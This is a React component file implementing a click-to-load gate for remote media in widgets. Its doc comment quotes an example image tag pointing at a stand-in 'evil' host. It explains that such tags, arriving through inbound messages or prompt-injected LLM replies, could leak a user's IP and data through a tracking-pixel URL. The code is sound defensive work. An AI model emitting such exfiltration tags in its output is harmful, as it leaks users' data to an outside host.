import { useState, type ReactNode } from 'react';
import { isRemoteMediaSrc, remoteMediaHost } from './media-url';

interface RemoteMediaGateProps {
  /** Sanitized sources (output of the safe*Src helpers) the children would load. */
  srcs: Array<string | undefined>;
  /** Noun shown on the button, e.g. "image" or "video". */
  kind: string;
  /** Optional caption (e.g. image alt text) shown before the button text. */
  label?: string;
  children: ReactNode;
}

/**
 * Click-to-load gate for widget media. Widget tags are parsed from any rendered
 * content — inbound channel messages, prompt-injected LLM replies — so loading
 * `<image data='{"src":"https://evil/pixel?d=..."}' />` on render is a read
 * receipt, an IP leak and a URL exfiltration channel (same policy as remote
 * markdown images in MarkdownContent). App-produced media (data: URIs, same-origin
 * URLs) is not remote and renders immediately.
 */
export function RemoteMediaGate({ srcs, kind, label, children }: RemoteMediaGateProps) {
  const [allowed, setAllowed] = useState(false);
  const remote = srcs.filter((src): src is string => !!src && isRemoteMediaSrc(src));

  if (allowed || remote.length === 0) return <>{children}</>;

  const hosts = Array.from(new Set(remote.map(remoteMediaHost))).join(', ');
  return (
    <button
      type="button"
      onClick={() => setAllowed(true)}
      title={`Load remote ${kind} from ${remote.join(' ')}`}
      className="inline-flex items-center gap-1 rounded bg-bg-tertiary px-2 py-1 text-xs text-text-muted hover:text-primary dark:bg-dark-bg-tertiary dark:text-dark-text-muted"
    >
      {label ? `[${label}] ` : ''}Load remote {kind} from {hosts}
    </button>
  );
}
